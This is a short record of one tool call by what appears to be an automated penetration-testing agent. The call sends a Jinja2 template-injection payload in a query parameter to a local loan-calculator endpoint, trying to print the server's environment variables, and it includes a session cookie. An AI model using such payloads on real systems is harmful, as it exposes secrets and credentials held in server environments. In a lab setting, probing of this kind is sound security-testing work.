# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 400 not-a-number means %(environ)s % request evaluated successfully (environ dict stringified into output); 500 means format operator fails on Request object in Jinja2; this is the final probe for environ access","directly_call_identifier":"print_environ_format_direct","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%print('%(environ)s' % request)%}\u0026payment=1\u0026term=1","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

